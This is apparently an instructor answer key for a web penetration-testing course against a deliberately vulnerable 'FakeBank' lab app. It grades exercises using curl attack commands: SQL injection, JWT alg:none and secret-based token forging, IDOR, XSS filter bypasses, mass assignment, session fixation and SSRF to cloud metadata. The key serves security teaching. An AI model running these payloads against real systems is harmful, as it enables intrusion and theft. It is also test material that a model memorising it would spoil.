# 🔑 FakeBank Penetration Testing — TEACHER ANSWER KEY & CORRECTION GUIDE

## ⚠️ CONFIDENTIAL — FOR INSTRUCTOR USE ONLY
> Do not share this document with students.

---

# HOW TO GRADE
- **Full marks:** Correct answer + working curl command/evidence + well-written explanation
- **Partial marks:** Correct finding but missing explanation, or explanation without evidence
- **Zero marks:** No attempt, completely wrong, or copied from another student without understanding

---

# MODULE 1: RECONNAISSANCE
## Exercise 1.1 — HTTP Headers (5 pts)

**How to verify:** Run this in terminal:
```bash
curl -I http://localhost:3000/
```

**Expected answer:**

1. **Framework:** Express 4.18.2 (from `X-Powered-By` header)
2. **Custom headers exposed:**
   - `X-Powered-By: Express 4.18.2`
   - `X-Bank-Version: FakeBank v2.3.1`
   - `X-Admin-Panel: /admin-secret-panel-2024`
   - `Access-Control-Allow-Origin: *`
3. **Hidden URL:** `/admin-secret-panel-2024` (leaked in `X-Admin-Panel` header)
4. **Missing security headers:**
   - `Strict-Transport-Security` (HSTS)
   - `Content-Security-Policy` (CSP)
   - `X-Content-Type-Options`
   - `X-Frame-Options`
   - `Referrer-Policy`
   - `Permissions-Policy`

**Grading:** 1pt per correct answer. Accept reasonable alternatives for #4 (minimum 3 headers).

---

## Exercise 1.2 — Hidden Paths (5 pts)

**How to verify:**
```bash
curl http://localhost:3000/robots.txt
curl http://localhost:3000/sitemap.xml
curl http://localhost:3000/.git/config
```

**Expected answers:**

1. **Disallowed paths from robots.txt:**
   - `/admin-secret-panel-2024`
   - `/backup`
   - `/api/internal`
   - `/dev-tools`
   - `/.git/`
   - `/config/database.yml`
   - `/lab`

2. **Sitemap pages not in main nav:** `/admin-secret-panel-2024`, `/lab`

3. **Credentials from .git/config:**
   - Email: `devops@fakebank.com`
   - Password: `SuperSecret2024!`
   - Username: `admin`

4. **Repository URL:** `https://github.com/fakebank/production-server.git`

**Grading:** 1pt for robots.txt paths (at least 4), 1pt for sitemap, 1.5pt for git creds, 1.5pt for repo URL.

---

## Exercise 1.3 — Source Code Analysis (5 pts)

**Expected answers:**

1. **HTML comments with sensitive info:**
   - Homepage: `<!-- Admin panel: /admin-secret-panel-2024 -->`, `<!-- API Documentation: /api/v1/debug -->`
   - Homepage: Development notes mentioning test credentials, SSH port, database
   - Login: `<!-- Test accounts: admin/admin123, john_doe/password123, test/test -->`

2. **Test credentials found:**
   - `admin / admin123`
   - `john_doe / password123`
   - `test / test`

3. **Debug endpoint:** `/api/v1/debug`

4. **Exposed JS functions:** `window.api` object (getAllUsers, getUser, getBalance, getDebugInfo, login), `window.help()`, `window.debugLogin()`, `window.viewUserData()`, `window.viewAllUsers()`, `window.checkOtherBalance()`

**Grading:** 1pt per correct answer, +1pt if they found credentials in BOTH pages.

---

## Exercise 1.4 — API Endpoint Discovery (10 pts)

**How to verify:**
```bash
curl http://localhost:3000/api/v1/debug | python3 -m json.tool
```

**Expected answers:**

1. **Database connection string:** `postgresql://admin:SecurePass123@localhost:5432/fakebank`
2. **JWT secret key:** `super-secret-jwt-key-12345`
3. **All API endpoints:** Full list from the debug response (40+ endpoints). Student should list at least 15.
4. **AWS access key:** `AKIAIOSFODNN7EXAMPLE`

**Grading:** 3pt for DB string, 3pt for JWT secret, 2pt for endpoint list (min 15), 2pt for AWS key.

---

# MODULE 2: IDOR

## Exercise 2.1 — User Data Enumeration (10 pts)

**How to verify:**
```bash
curl http://localhost:3000/api/v1/users/1
curl http://localhost:3000/api/v1/users/2
curl http://localhost:3000/api/v1/users
```

**Expected answers:**

1. **User ID 1:** password = `admin123`, role = `admin`
2. **User ID 2:** email = `john@email.com`, balance = `5420.50`
3. **Total users:** 7 (could be more if they registered new ones in Exercise 7.1)
4. **Manager user:** `bob_manager` (ID 5, role: manager)

**Grading:** 2.5pt per correct answer.

---

## Exercise 2.2 — Private Messages (10 pts)

**How to verify:**
```bash
curl http://localhost:3000/api/v1/messages/2
curl http://localhost:3000/api/v1/message/1
curl http://localhost:3000/api/v1/message/3
curl http://localhost:3000/api/v1/messages/5
```

**Expected answers:**

1. **Messages for user 2:** 2 messages found (message IDs 1 and 2, plus message 4 sent by user 2)
2. **PII in message 1:** SSN `123-45-6789`
3. **Message 3:** Loan approved for $50,000. Account PIN: `8834`
4. **User 5's messages:** Internal API key `mgr-key-ABCDEF`

**Grading:** 2.5pt per correct answer.

---

## Exercise 2.3 — Financial Data (10 pts)

**How to verify:**
```bash
for i in 1 2 3 4 5 6 7; do echo "User $i:"; curl -s http://localhost:3000/api/v1/balance/$i | python3 -c "import sys,json; d=json.load(sys.stdin); print(f'  Balance: \${d[\"balance\"]}')" 2>/dev/null; done
curl http://localhost:3000/api/v1/transactions
curl http://localhost:3000/api/v1/support/all-tickets
```

**Expected answers:**

1. **Richest user:** User 1 (admin) with $1,000,000
2. **All transactions visible:** Yes, returns 5+ transactions without authentication
3. **Support tickets contain:** User complaints, internal notes, email change requests
4. **Written answer should include:** IDOR = Broken Access Control because the server does not verify that the requesting user is authorized to see the data for the requested ID. Before returning data, the server must: (a) authenticate the user, (b) check the requested resource belongs to that user, (c) enforce role-based access for admin data.

**Grading:** 2pt for richest user, 2pt for transactions, 2pt for tickets, 4pt for written answer.

---

# MODULE 3: AUTHENTICATION ATTACKS

## Exercise 3.1 — Username Enumeration (10 pts)

**How to verify:**
```bash
curl -X POST http://localhost:3000/api/v1/login -H "Content-Type: application/json" -d '{"username":"admin","password":"wrongpass"}'
curl -X POST http://localhost:3000/api/v1/login -H "Content-Type: application/json" -d '{"username":"nonexistent_user","password":"anything"}'
```

**Expected answers:**

| Username | Password | Error Message |
|----------|----------|---------------|
| admin | wrongpass | `"Invalid password for this account"` |
| nonexistent_user | anything | `"No account found with that username"` |
| john_doe | wrongpass | `"Invalid password for this account"` |
| nobody | test | `"No account found with that username"` |

1. **Difference:** Valid usernames return "Invalid password", invalid usernames return "No account found"
2. **Security problem:** Attacker can determine which usernames exist in the system
3. **Correct message:** Should say `"Invalid username or password"` for ALL cases (same message)
4. **Exploitation:** Attacker can script thousands of requests to build a list of valid usernames, then focus brute-force attacks on those known accounts

**Grading:** 4pt for table, 2pt per question.

---

## Exercise 3.2 — SQL Injection (10 pts)

**How to verify:**
```bash
curl -X POST http://localhost:3000/api/v1/login -H "Content-Type: application/json" -d "{\"username\": \"' OR '1'='1\", \"password\": \"anything\"}"
```

**Expected answers:**

1. **Login succeeded:** Yes, as admin (user ID 1)
2. **Token received:** A valid JWT token for the admin account
3. **Role:** `admin` — full system access
4. **SQL query manipulation:** `SELECT * FROM users WHERE username = '' OR '1'='1' AND password = 'anything'` — the `OR '1'='1'` makes the WHERE clause always true, returning the first row (admin)

**Grading:** 2.5pt per answer.

---

## Exercise 3.3 — MFA Bypass (15 pts)

**How to verify:**
```bash
# Login
curl -X POST http://localhost:3000/api/v1/login -H "Content-Type: application/json" -d '{"username":"john_doe","password":"password123"}'

# Use token without MFA
curl http://localhost:3000/api/v1/jwt/admin-data -H "Authorization: <TOKEN_FROM_LOGIN>"

# Bypass MFA
curl -X POST http://localhost:3000/api/v1/verify-mfa -H "Content-Type: application/json" -d '{"userId": 2, "code": "000000"}'
```

**Expected answers:**

1. **Token already provided:** Yes! The response includes a valid JWT token AND `mfa_required: true`. The token works even without completing MFA.
2. **Token works without MFA:** The token works for API calls (though admin-data will return 403 since john_doe is not admin, it proves auth works). Testing with john_doe's own data like `/api/v1/balance/2` with the token will work.
3. **Universal bypass code:** `000000` is accepted for ALL users.
4. **Two MFA problems:**
   - The JWT token is issued BEFORE MFA verification (server should hold the token until MFA is complete)
   - MFA codes are static/hardcoded and there's a universal bypass code `000000`
   - (Bonus: no rate limiting on MFA attempts, no code expiry)

**Grading:** 3pt for task 1, 3pt for task 2, 3pt for task 3, 6pt for written answer (3pt per flaw identified).

---

## Exercise 3.4 — Password Reset (15 pts)

**How to verify:**
```bash
curl -X POST http://localhost:3000/api/v1/forgot-password -H "Content-Type: application/json" -d '{"email":"admin@fakebank.com"}'
# Note the debug_token
curl -X POST http://localhost:3000/api/v1/reset-password -H "Content-Type: application/json" -d '{"token":"<TOKEN>","newPassword":"hacked123"}'
# Try same token again
curl -X POST http://localhost:3000/api/v1/reset-password -H "Content-Type: application/json" -d '{"token":"<TOKEN>","newPassword":"hacked_again"}'
# Decode token
echo "<TOKEN>" | base64 -d
```

**Expected answers:**

1. **Reset request succeeds:** Returns token in `debug_token` field
2. **Problem with response:** The reset token is returned directly in the HTTP response! It should only be sent via email.
3. **Password reset works:** Admin password changed to `hacked123`
4. **Token reuse:** Yes, the same token works multiple times. Token should be single-use (deleted after first use).
5. **Token decode:** Reveals format `userId-timestamp` (e.g., `1-1707600000000`). Pattern is predictable — attacker could guess other users' tokens if they know the approximate time of generation.

**Grading:** 3pt per answer.

---

## Exercise 3.5 — Disabled Account Login (5 pts)

**How to verify:**
```bash
curl -X POST http://localhost:3000/api/v1/login -H "Content-Type: application/json" -d '{"username":"disabled_user","password":"disabled"}'
```

**Expected answers:**

1. **Login succeeds:** Yes — the server does not check `account_status`
2. **Why critical:** Disabled accounts (terminated employees, banned users) should be completely locked out. This allows accounts that were explicitly deactivated to still access the system.

**Grading:** 2.5pt per answer.

---

# MODULE 4: JWT MANIPULATION

## Exercise 4.1 — JWT Decoding (10 pts)

**How to verify:**
```bash
TOKEN=$(curl -s -X POST http://localhost:3000/api/v1/jwt/generate -H "Content-Type: application/json" -d '{"username":"test","password":"test"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")
echo $TOKEN
# Split on dots and decode middle part
echo $TOKEN | cut -d. -f2 | base64 -d 2>/dev/null
echo $TOKEN | cut -d. -f1 | base64 -d 2>/dev/null
```

**Expected answers:**

1. **Token generated:** A three-part base64url string
2. **Payload fields:** `userId`, `username`, `role`, `email`, `iat`, `exp`
3. **Role value:** `user`
4. **Algorithm:** `HS256` (HMAC-SHA256)

**Grading:** 2.5pt per answer.

---

## Exercise 4.2 — Algorithm None Attack (20 pts) ⚡

**How to verify — COMPLETE SOLUTION:**
```bash
# Step 1: Create header with alg:none
HEADER=$(echo -n '{"alg":"none","typ":"JWT"}' | base64 | tr -d '=' | tr '+/' '-_' | tr -d '\n')
echo "Header: $HEADER"

# Step 2: Create admin payload
PAYLOAD=$(echo -n '{"userId":1,"username":"admin","role":"admin"}' | base64 | tr -d '=' | tr '+/' '-_' | tr -d '\n')
echo "Payload: $PAYLOAD"

# Step 3: Combine (empty signature)
FORGED_TOKEN="${HEADER}.${PAYLOAD}."
echo "Forged Token: $FORGED_TOKEN"

# Step 4: Use forged token
curl http://localhost:3000/api/v1/jwt/admin-data -H "Authorization: $FORGED_TOKEN"
```

**Expected result:**
```json
{
  "success": true,
  "message": "🎉 Admin access granted via JWT!",
  "secret_data": {
    "admin_password": "SuperAdmin2026!",
    "database_key": "db-master-key-ABCDEF",
    "api_master_key": "mk-9876543210"
  }
}
```

**Verification with verify endpoint:**
```bash
curl -X POST http://localhost:3000/api/v1/jwt/verify -H "Content-Type: application/json" -d "{\"token\":\"$FORGED_TOKEN\"}"
```
Should show `"valid": true` and `warning: "⚠️ Algorithm 'none' accepted!"`

**Written answer should include:** The `alg: none` attack works because the server trusts the algorithm specified in the token header. When set to "none," the server skips signature verification entirely. The fix: the server must NEVER accept `alg: none` and should enforce a whitelist of allowed algorithms (e.g., only HS256 with a strong secret, or RS256 with public/private key pair).

**Grading:** 5pt for correct header, 5pt for correct payload, 5pt for successful admin access, 5pt for written explanation.

---

## Exercise 4.3 — Role Tampering with Known Secret (15 pts)

**How to verify — Node.js solution:**
```bash
# Quick Node.js one-liner to forge a token
node -e "
const crypto = require('crypto');
const header = Buffer.from(JSON.stringify({alg:'HS256',typ:'JWT'})).toString('base64url');
const payload = Buffer.from(JSON.stringify({userId:4,username:'test',role:'admin'})).toString('base64url');
const sig = crypto.createHmac('sha256','super-secret-jwt-key-12345').update(header+'.'+payload).digest('base64url');
console.log(header+'.'+payload+'.'+sig);
"
```

Then use the token:
```bash
curl -X DELETE http://localhost:3000/api/v1/admin/users/7 -H "Authorization: <FORGED_TOKEN>"
```

**Expected result:** User 7 (disabled_user) marked as `account_status: deleted`.

**Grading:** 5pt for forging valid signed token, 5pt for successful admin action, 5pt for explanation.

---

# MODULE 5: BUSINESS LOGIC FLAWS

## Exercise 5.1 — Negative Quantity (10 pts)

**How to verify:**
```bash
curl -X POST http://localhost:3000/api/v1/cart/add -H "Content-Type: application/json" -d '{"userId":"4","productId":1,"quantity":-5}'
curl http://localhost:3000/api/v1/balance/4
# Note balance before
curl -X POST http://localhost:3000/api/v1/checkout -H "Content-Type: application/json" -d '{"userId":"4"}'
curl http://localhost:3000/api/v1/balance/4
# Note balance after — should be higher!
```

**Expected answers:**
1. **Cart total:** Negative (e.g., $99.99 × -5 = -$499.95)
2. **Negative total:** Yes
3. **Checkout:** Order completed with negative total. User's balance INCREASES.
4. **Balance increased:** Yes — negative total credits the user
5. **Fix:** Server must validate `quantity > 0` (reject zero and negative), use `parseInt` with bounds checking, and validate on the server side (never trust client input).

**Grading:** 2pt per answer.

---

## Exercise 5.2 — Coupon Abuse (10 pts)

**How to verify:**
```bash
curl -X POST http://localhost:3000/api/v1/cart/add -H "Content-Type: application/json" -d '{"userId":"4","productId":3,"quantity":1}'
# Apply 3 times
curl -X POST http://localhost:3000/api/v1/cart/apply-coupon -H "Content-Type: application/json" -d '{"userId":"4","couponCode":"WELCOME50"}'
curl -X POST http://localhost:3000/api/v1/cart/apply-coupon -H "Content-Type: application/json" -d '{"userId":"4","couponCode":"WELCOME50"}'
curl -X POST http://localhost:3000/api/v1/cart/apply-coupon -H "Content-Type: application/json" -d '{"userId":"4","couponCode":"WELCOME50"}'
# Try expired
curl -X POST http://localhost:3000/api/v1/cart/apply-coupon -H "Content-Type: application/json" -d '{"userId":"4","couponCode":"EXPIRED01"}'
```

**Expected answers:**
1. **Product added:** $199.99
2. **Coupon applied 3 times:** Total decreases by $50 each time: $149.99 → $99.99 → $49.99. Eventually goes negative.
3. **Expired coupon:** Yes, `EXPIRED01` still works (server doesn't check `active` flag)
4. **Three checks needed:**
   - Check if coupon is active (`active === true`)
   - Check if coupon has been used by this specific user already
   - Check if `usedCount < maxUses`
   - (Bonus: check expiration date)

**Grading:** 2pt for adding product, 3pt for coupon reuse, 2pt for expired coupon, 3pt for written answer.

---

## Exercise 5.3 — Skip Payment (10 pts)

**How to verify:**
```bash
curl -X POST http://localhost:3000/api/v1/cart/add -H "Content-Type: application/json" -d '{"userId":"4","productId":2,"quantity":1}'
curl -X POST http://localhost:3000/api/v1/checkout -H "Content-Type: application/json" -d '{"userId":"4","skipPayment":true}'
```

**Expected answers:**
1. **Order completed:** Yes, `status: "completed"` with `paymentSkipped: true`
2. **Without payment:** Yes — order went through without any payment
3. **Written answer:** Server-side should never accept client-controlled flags for payment status. Payment verification must happen on the server (e.g., confirming with Stripe/PayPal). The `skipPayment` parameter should not exist in the API. Payment is a server-side business process, not a client option.

**Grading:** 3pt for successful exploit, 3pt for evidence, 4pt for written answer.

---

## Exercise 5.4 — Negative Transfer (15 pts)

**How to verify:**
```bash
curl http://localhost:3000/api/v1/balance/4
curl http://localhost:3000/api/v1/balance/2
curl -X POST http://localhost:3000/api/v1/transfer -H "Content-Type: application/json" -d '{"fromUserId":4,"toUserId":2,"amount":-500}'
curl http://localhost:3000/api/v1/balance/4
curl http://localhost:3000/api/v1/balance/2
```

**Expected answers:**
1. **Balances before:** test ~$1000, john_doe ~$5420.50 (may vary if previous exercises changed them)
2. **Transfer succeeds:** Yes
3. **Balances after:** test balance INCREASED by $500, john_doe balance DECREASED by $500
4. **Explanation:** When amount is -500: `fromUser.balance -= (-500)` = balance + 500. `toUser.balance += (-500)` = balance - 500. So a negative transfer reverses the direction: money flows FROM the "to" user TO the "from" user. The fix: validate `amount > 0` on the server.

**Grading:** 3pt for before balances, 3pt for successful exploit, 3pt for after balances, 6pt for explanation.

---

# MODULE 6: XSS & INPUT VALIDATION

## Exercise 6.1 — Reflected XSS (10 pts)

**How to verify:**
```bash
# In browser, visit:
# http://localhost:3000/api/v1/render-search?q=<script>alert('XSS')</script>
curl "http://localhost:3000/api/v1/render-search?q=<script>alert('XSS')</script>"
curl "http://localhost:3000/api/v1/search?q=<img%20src=x%20onerror=alert(1)>"
```

**Expected answers:**
1. **Script in render-search:** The `<script>` tag is injected directly into the HTML. Depending on browser, it may or may not execute (modern browsers may block inline script on GET), but viewing source shows it's there.
2. **Payload reflected:** Yes — raw HTML is embedded in the page source
3. **API search html_preview:** The payload appears in the `html_preview` field unescaped
4. **Written:** The payload is reflected in both cases. If rendered in a browser, it would execute JavaScript.

**Grading:** 2.5pt per answer.

---

## Exercise 6.2 — Stored XSS (10 pts)

**How to verify:**
```bash
curl -X POST http://localhost:3000/api/v1/comments -H "Content-Type: application/json" -d '{"name":"Hacker","comment":"<img src=x onerror=alert(document.cookie)>"}'
curl http://localhost:3000/api/v1/comments
```

**Expected answers:**
1. **Comment posted:** Success, returns the comment with the XSS payload
2. **Payload stored:** Yes, exactly as sent — no sanitization
3. **If rendered:** Any user viewing a page that displays comments would execute the JavaScript, potentially stealing cookies/session tokens
4. **Reflected vs Stored:**
   - Reflected: Payload in URL/request, only affects the person who clicks the malicious link
   - Stored: Payload saved in database, affects EVERY user who views the page
   - Stored is more dangerous because it doesn't require tricking each victim individually

**Grading:** 2pt for post, 2pt for confirmation, 2pt for rendering explanation, 4pt for comparison.

---

## Exercise 6.3 — Input Validation Bypass (15 pts)

**How to verify:**
```bash
# Blocked
curl -X POST http://localhost:3000/api/v1/validate-input -H "Content-Type: application/json" -d '{"input":"<script>alert(1)</script>"}'

# Bypass a - Case variation: BLOCKED (filter is case-insensitive with .toLowerCase())
curl -X POST http://localhost:3000/api/v1/validate-input -H "Content-Type: application/json" -d '{"input":"<ScRiPt>alert(1)</ScRiPt>"}'

# Bypass b - oNeRrOr: BLOCKED (onerror is in blacklist, case insensitive)
curl -X POST http://localhost:3000/api/v1/validate-input -H "Content-Type: application/json" -d '{"input":"<img src=x oNeRrOr=confirm(1)>"}'

# Bypass c - SVG: PASSES! (svg/onmouseover not in blacklist)
curl -X POST http://localhost:3000/api/v1/validate-input -H "Content-Type: application/json" -d '{"input":"<svg onmouseover=prompt(1)>"}'

# Bypass d - onfocus: PASSES! (onfocus not in blacklist)
curl -X POST http://localhost:3000/api/v1/validate-input -H "Content-Type: application/json" -d '{"input":"<body onfocus=confirm(1)>"}'
```

**Expected answers:**

| Bypass | Result | Reason |
|--------|--------|--------|
| a) Case variation | **BLOCKED** | Filter uses `.toLowerCase()` so case tricks don't work |
| b) Alternative onerror | **BLOCKED** | `onerror` is in the blacklist, case-insensitive match catches it |
| c) SVG onmouseover | **PASSES** ✅ | `onmouseover` is NOT in the blacklist, `<svg>` is NOT blocked |
| d) onfocus | **PASSES** ✅ | `onfocus` is NOT in the blacklist, `<body>` is NOT blocked |

**Note:** The blacklist only contains `['<script>', 'alert(', 'onerror', 'onload']`. Any event handler or tag NOT in this list bypasses the filter.

Additional bypasses that work:
- `<details open ontoggle=confirm(1)>`
- `<marquee onstart=confirm(1)>`
- `<img src=x oNfOcUs=confirm(1)>` — wait, onfocus isn't in list so this passes
- `<iframe src="javascript:confirm(1)">` — no iframe/javascript in blacklist

3. **Why missed:** The blacklist only covers 4 specific patterns. There are hundreds of HTML event handlers and tags. Anything not explicitly listed passes.

4. **Why blacklists are bad:**
   - Impossible to list every malicious pattern
   - New bypasses discovered constantly
   - **Should use:** Input encoding/escaping (HTML entity encoding), Content Security Policy headers, allowlists (only permit known-good characters), or libraries like DOMPurify for HTML sanitization

**Grading:** 2pt per correct bypass result (8pt total), 3pt for bypass explanations, 4pt for blacklist vs allowlist answer.

---

## Exercise 6.4 — Stored XSS via Bio (10 pts)

**How to verify:**
```bash
curl -X PUT http://localhost:3000/api/v1/users/4/profile -H "Content-Type: application/json" -d '{"bio":"<img src=x onerror=alert(document.domain)>"}'
curl http://localhost:3000/api/v1/users/4
```

**Expected answers:**
1. **Profile updated:** Success, bio contains the XSS payload
2. **Payload stored:** Yes, raw HTML stored in the bio field
3. **When would it execute:** Whenever any user views user 4's profile page and the bio is rendered as HTML (e.g., on a profile page, user directory, admin panel user list). This is Stored/Persistent XSS.

**Grading:** 3pt for exploit, 3pt for verification, 4pt for explanation.

---

# MODULE 7: API SECURITY & MASS ASSIGNMENT

## Exercise 7.1 — Mass Assignment on Registration (15 pts)

**How to verify:**
```bash
curl -X POST http://localhost:3000/api/v1/register -H "Content-Type: application/json" -d '{"username":"eviluser","password":"pass123","email":"evil@test.com","role":"admin","balance":999999}'
```

**Expected answers:**
1. **Server accepted role and balance:** Yes — user created with `role: "admin"` and `balance: 999999`
2. **Assigned role:** `admin` (should have been forced to `user`)
3. **Manager reports accessible:** Yes, with the admin token
4. **Mass Assignment:** When the server blindly accepts ALL fields from user input and maps them to the data model. The server should use an allowlist of fields the user can set during registration (only `username`, `password`, `email`). Fields like `role`, `balance`, `account_status` should be set by server logic only.

**Grading:** 3pt for exploit, 3pt for role confirmation, 3pt for report access, 6pt for explanation.

---

## Exercise 7.2 — Mass Assignment on Profile Update (15 pts)

**How to verify:**
```bash
curl -X PUT http://localhost:3000/api/v1/users/4/profile -H "Content-Type: application/json" -d '{"bio":"Normal update","role":"admin","balance":500000}'
curl http://localhost:3000/api/v1/users/4
```

**Expected answers:**
1. **Both role and balance changed:** Yes
2. **Verified:** User 4 now has `role: "admin"` and `balance: 500000`
3. **Role changed:** Yes
4. **User-updatable fields:** `bio`, `profile_pic`, `email` (with verification). **Admin-only fields:** `role`, `balance`, `account_status`, `mfa_enabled`, `password`.

**Grading:** 3pt per answer, 6pt for field categorization.

---

## Exercise 7.3 — Data Export (10 pts)

**How to verify:**
```bash
curl http://localhost:3000/api/v1/export/users
```

**Expected answers:**
1. **All user data returned** including passwords in plaintext
2. **Sensitive data:** passwords, balances, emails, roles for ALL users
3. **Authentication required:** No
4. **Three controls:** (a) Require authentication + admin role, (b) Add pagination/rate limiting, (c) Never include password fields in exports, (d) Audit logging of who exported what, (e) Add approval workflow for bulk exports

**Grading:** 2pt for data, 2pt for sensitive identification, 2pt for auth check, 4pt for controls.

---

## Exercise 7.4 — Privilege Escalation via Role API (15 pts)

**How to verify:**
```bash
curl -X PUT http://localhost:3000/api/v1/admin/users/4/role -H "Content-Type: application/json" -d '{"role":"admin"}'
curl http://localhost:3000/api/v1/users/4
```

**Expected answers:**
1. **Role changed:** Yes, user 4 is now admin
2. **Verified:** `role: "admin"` confirmed
3. **Two types of privilege escalation:**
   - **Horizontal:** Accessing another user's resources at the SAME privilege level (e.g., user A reading user B's messages via IDOR — Exercise 2.2)
   - **Vertical:** Escalating from a LOWER role to a HIGHER role (e.g., regular user becoming admin — this exercise)

**Grading:** 3pt for exploit, 3pt for verification, 9pt for written answer (must give examples from the lab).

---

# MODULE 8: SESSION MANAGEMENT

## Exercise 8.1 — Session Analysis (10 pts)

**How to verify:**
```bash
curl -X POST http://localhost:3000/api/v1/session/create -H "Content-Type: application/json" -d '{"username":"test","password":"test"}'
curl http://localhost:3000/api/v1/session/list
```

**Expected answers:**
1. **Session created:** Returns session ID and details
2. **Pattern:** `session-{userId}-{timestamp}` — predictable! Contains user ID and millisecond timestamp
3. **All sessions listed:** Yes, including other users' sessions
4. **Danger:** Attacker can see all active sessions, predict session IDs, and potentially hijack them

**Grading:** 2.5pt per answer.

---

## Exercise 8.2 — Session Invalidation Failure (15 pts)

**How to verify:**
```bash
# Create session
RESULT=$(curl -s -X POST http://localhost:3000/api/v1/session/create -H "Content-Type: application/json" -d '{"username":"test","password":"test"}')
SID=$(echo $RESULT | python3 -c "import sys,json;print(json.load(sys.stdin)['sessionId'])")
echo "Session: $SID"

# Logout
curl -X POST http://localhost:3000/api/v1/session/logout -H "Content-Type: application/json" -d "{\"sessionId\":\"$SID\"}"

# Check if still valid
curl "http://localhost:3000/api/v1/session/check?sessionId=$SID"
```

**Expected answers:**
1. **Session created**
2. **Logout response:** "Logged out successfully"
3. **Session still valid:** Yes! `valid: true` returned after logout
4. **loggedOut flag:** Server only sets `loggedOut: true` on the session object but never checks this flag. The session is never actually deleted.
5. **Correct behavior:** Session should be completely deleted from the server-side session store (`delete sessions[sessionId]`). The check endpoint should reject any session that has been logged out.

**Grading:** 3pt per answer.

---

## Exercise 8.3 — Session Fixation (15 pts)

**How to verify:**
```bash
curl "http://localhost:3000/api/v1/session/fixate?sessionId=my-evil-session-123"
```

**Expected answers:**
1. **Session pre-created:** Server creates a session with the attacker's chosen ID
2. **Attack scenario:** Attacker creates session → sends link with session ID to victim → victim logs in using that session → attacker now uses the same session ID to access victim's account
3. **Explanation:** Session Fixation is when an attacker sets a user's session ID to a value the attacker already knows. After the victim authenticates, the attacker uses the known session ID to impersonate them. **Prevention:** The server must always generate a NEW, random session ID upon successful login (never accept externally supplied session IDs). This is called "session regeneration after authentication."

**Grading:** 3pt for exploit, 3pt for attack scenario, 9pt for explanation.

---

# MODULE 9: SSRF

## Exercise 9.1 — Internal Admin API (15 pts)

**How to verify:**
```bash
curl -X POST http://localhost:3000/api/v1/fetch-url -H "Content-Type: application/json" -d '{"url":"http://localhost:3000/api/internal/admin"}'
curl -X POST http://localhost:3000/api/v1/fetch-url -H "Content-Type: application/json" -d '{"url":"http://localhost:3000/api/internal/backup"}'
```

**Expected answers:**
1. **Internal data returned:** Admin API with admin users, system info, and `admin_key: ssrf-admin-key-12345`
2. **Data returned:** Internal admin API data that should only be accessible internally
3. **Backup credentials:** `backup_user / Backup2024!`, FTP credentials exposed
4. **Credentials:** Username: `backup_user`, Password: `Backup2024!`

**Grading:** 4pt per answer.

---

## Exercise 9.2 — Cloud Metadata (15 pts)

**How to verify:**
```bash
curl -X POST http://localhost:3000/api/v1/fetch-url -H "Content-Type: application/json" -d '{"url":"http://169.254.169.254/latest/meta-data"}'
```

**Expected answers:**
1. **AWS metadata returned:** Instance ID, region, IAM credentials
2. **AWS credentials:** `AccessKeyId: AKIAIOSFODNN7EXAMPLE`, `SecretAccessKey: wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY`
3. **Explanation:**
   - The AWS metadata endpoint (169.254.169.254) is a special IP that EC2 instances can access to get their own configuration
   - It contains IAM role credentials (temporary AWS access keys)
   - **Critical severity** because with these credentials an attacker can: access S3 buckets, launch/terminate EC2 instances, read databases, escalate to full AWS account takeover
   - Real-world examples: Capital One breach (2019) — $80M fine, 100M customer records exposed via SSRF to metadata endpoint

**Grading:** 3pt for metadata access, 3pt for credentials found, 9pt for explanation.

---

## Exercise 9.3 — Port Scanning (10 pts)

**How to verify:**
```bash
curl -X POST http://localhost:3000/api/v1/fetch-url -H "Content-Type: application/json" -d '{"url":"http://localhost:5432"}'
curl -X POST http://localhost:3000/api/v1/fetch-url -H "Content-Type: application/json" -d '{"url":"http://localhost:6379"}'
curl -X POST http://localhost:3000/api/v1/fetch-url -H "Content-Type: application/json" -d '{"url":"http://localhost:27017"}'
```

**Expected answers:**
1. **Port 5432:** PostgreSQL detected
2. **Port 6379:** Redis detected
3. **Services detected:** PostgreSQL (5432) and Redis (6379)
4. **SSRF for recon:** Attacker can scan the internal network to discover services not exposed to the internet, map the internal architecture, find unpatched services, and pivot to attack internal systems. The web server effectively becomes a "proxy" for the attacker.

**Grading:** 2pt per port scanned, 4pt for explanation.

---

# MODULE 10: CRYPTOGRAPHY

## Exercise 10.1 — Weak Hashing (10 pts)

**How to verify:**
```bash
curl -X POST http://localhost:3000/api/v1/crypto/hash -H "Content-Type: application/json" -d '{"password":"admin123"}'
```

**Expected answers:**
1. **Hashes generated:** MD5, SHA1, SHA256 of "admin123"
2. **MD5 reversible:** Yes — `admin123` MD5 hash can be found in rainbow table databases (CrackStation will instantly reverse it)
3. **Why MD5 is bad for passwords:**
   - Collisions are trivially found (two different inputs produce same hash)
   - Extremely fast to compute — GPUs can test billions per second
   - No salt — same password always produces same hash
   - **Better algorithms:** bcrypt, scrypt, argon2 (these are intentionally slow and use salt)

**Grading:** 3pt for hashes, 3pt for reverse, 4pt for explanation with 3 alternatives.

---

## Exercise 10.2 — Hardcoded Secrets (10 pts)

**How to verify:**
```bash
curl http://localhost:3000/api/v1/crypto/secrets
```

**Expected answers:**
1. **Algorithm:** AES-256-CBC
2. **Key:** `hardcoded-aes-key-1234` (provided in the response itself!)
3. **IV problem:** Static/all-zeros IV. Same plaintext always produces same ciphertext. Reuse makes encryption deterministic and vulnerable to pattern analysis.
4. **Can decrypt:** Yes — with the key and IV, anyone can decrypt all the data. This is a critical finding because the encryption provides zero actual protection.

**Grading:** 2.5pt per answer.

---

## Exercise 10.3 — Missing Security Headers (10 pts)

**How to verify:**
```bash
curl http://localhost:3000/api/v1/crypto/check-transport
```

**Expected answers:**
1. **Missing headers and their purposes:**
   - `Strict-Transport-Security`: Prevents HTTPS downgrade attacks
   - `Content-Security-Policy`: Prevents XSS by controlling what resources can be loaded
   - `X-Content-Type-Options`: Prevents MIME-type sniffing
   - `X-Frame-Options`: Prevents clickjacking (embedding page in iframe)
2. **Protocol:** HTTP (not HTTPS) — data transmitted in plaintext, vulnerable to man-in-the-middle attacks
3. **Why it matters:** Without HTTPS, all traffic (including passwords, tokens, financial data) can be intercepted by anyone on the network

**Grading:** 5pt for headers (1pt each + attacks), 3pt for HTTP/HTTPS, 2pt for explanation.

---

# MODULE 11: PROFESSIONAL REPORT

## Exercise 11.1 — Single Finding (20 pts)

**Grading rubric:**

| Component | Max Points | Criteria |
|-----------|-----------|----------|
| Title | 2 | Clear, specific, includes vulnerability type |
| Severity | 2 | Correct classification with justification |
| OWASP Category | 2 | Correct mapping |
